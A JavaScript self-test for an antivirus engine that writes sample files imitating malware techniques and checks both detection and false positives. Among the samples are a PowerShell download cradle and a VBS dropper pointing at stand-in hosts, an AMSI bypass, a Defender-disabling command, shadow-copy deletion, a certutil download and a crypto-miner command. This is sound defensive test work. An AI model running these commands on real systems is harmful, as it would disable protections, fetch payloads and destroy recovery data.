'use strict';
// Engine self-test: generates benign test samples that mimic malware techniques,
// verifies they are detected, and verifies known-clean files are NOT flagged.
const fs = require('fs');
const path = require('path');
const zlib = require('zlib');
const { Scanner, EICAR } = require('../src/engine/scanner');
const definitions = require('../src/engine/definitions');

const dir = path.join(__dirname, 'samples');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });

function makeZip(entries) {
  const locals = []; const centrals = []; let off = 0;
  for (const [name, content] of entries) {
    const data = Buffer.from(content); const comp = zlib.deflateRawSync(data); const n = Buffer.from(name);
    const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(8, 8);
    lh.writeUInt32LE(comp.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(n.length, 26);
    const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(8, 10);
    ch.writeUInt32LE(comp.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(n.length, 28); ch.writeUInt32LE(off, 42);
    locals.push(lh, n, comp); centrals.push(ch, n); off += 30 + n.length + comp.length;
  }
  const cd = Buffer.concat(centrals); const e = Buffer.alloc(22); e.writeUInt32LE(0x06054b50, 0);
  e.writeUInt16LE(entries.length, 8); e.writeUInt16LE(entries.length, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, e]);
}

const b64 = Buffer.from('Write-Host "moth test payload"; '.repeat(8), 'utf16le').toString('base64');
const samples = {
  'eicar.com': EICAR,
  'cradle.ps1': "$c = New-Object Net.WebClient\nIEX $c.DownloadString('http://example.invalid/a.ps1')",
  'encoded.bat': `powershell.exe -NoP -W Hidden -Enc ${b64}`,
  'dropper.vbs': 'Set x = CreateObject("MSXML2.XMLHTTP")\nx.Open "GET","http://example.invalid/p.exe",False\nSet s = CreateObject("ADODB.Stream")\ns.SaveToFile "p.exe"\nCreateObject("WScript.Shell").Run "p.exe"',
  'tamper.ps1': 'Set-MpPreference -DisableRealtimeMonitoring $true',
  'amsi.ps1': "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
  'wipe.cmd': 'vssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled No',
  'lolbin.cmd': 'certutil -urlcache -split -f http://example.invalid/x.exe x.exe',
  'README_DECRYPT.txt': 'All your files have been encrypted! To get the decryption key send bitcoin to the wallet below. Your private key will be deleted in 72 hours.',
  'invoice.pdf.exe': Buffer.concat([Buffer.from('MZ'), Buffer.alloc(200)]),
  'archive.zip': makeZip([['docs/readme.txt', 'hello'], ['docs/payload.com', EICAR]]),
  'follina.docx': makeZip([['[Content_Types].xml', '<Types/>'], ['word/_rels/document.xml.rels', '<Relationship Target="mshta.exe ms-msdt:/id PCWDiagnostic" TargetMode="External"/>']]),
  'autorun.inf': '[autorun]\nopen=setup.exe\n',
  'miner.sh': './xmrig -o stratum+tcp://pool.invalid:3333 --donate-level 1 -a randomx',
};
for (const [n, c] of Object.entries(samples)) fs.writeFileSync(path.join(dir, n), c);

(async () => {
  const defs = definitions.load(path.join(__dirname, '..', 'definitions'), path.join(dir, '_userdefs'));
  console.log(`Definitions v${defs.version}: ${defs.ruleCount} rules, ${defs.signatureCount} signatures`);
  const scanner = new Scanner(defs, {});
  let fail = 0;
  for (const n of Object.keys(samples)) {
    const r = await scanner.scanFile(path.join(dir, n));
    const ok = r.threats.length > 0;
    if (!ok) fail++;
    console.log(`${ok ? 'DETECTED' : 'MISSED  '}  ${n.padEnd(20)} ${r.threats.map((t) => t.name).join(', ')}${r.suspicious ? ` [suspicious ${r.suspicious.score}]` : ''}`);
  }

  // False positive sweep over a large corpus of clean files.
  const roots = process.argv.slice(2).length ? process.argv.slice(2) : [path.join(__dirname, '..', 'node_modules')];
  let count = 0; const fps = [];
  const walk = async (d) => {
    for (const e of await fs.promises.readdir(d, { withFileTypes: true })) {
      const f = path.join(d, e.name);
      if (e.isDirectory()) await walk(f);
      else if (e.isFile() && scanner.shouldScan(f, true)) {
        count++;
        const r = await scanner.scanFile(f).catch(() => null);
        if (r && r.threats.length) fps.push(`${f}: ${r.threats.map((t) => `${t.name} [${t.details.join('; ')}]`).join(', ')}`);
      }
    }
  };
  for (const r of roots) await walk(r);
  console.log(`\nClean corpus: ${count} files scanned, ${fps.length} false positives`);
  fps.slice(0, 30).forEach((f) => console.log('  FP ' + f));
  process.exit(fail || fps.length ? 1 : 0);
})();
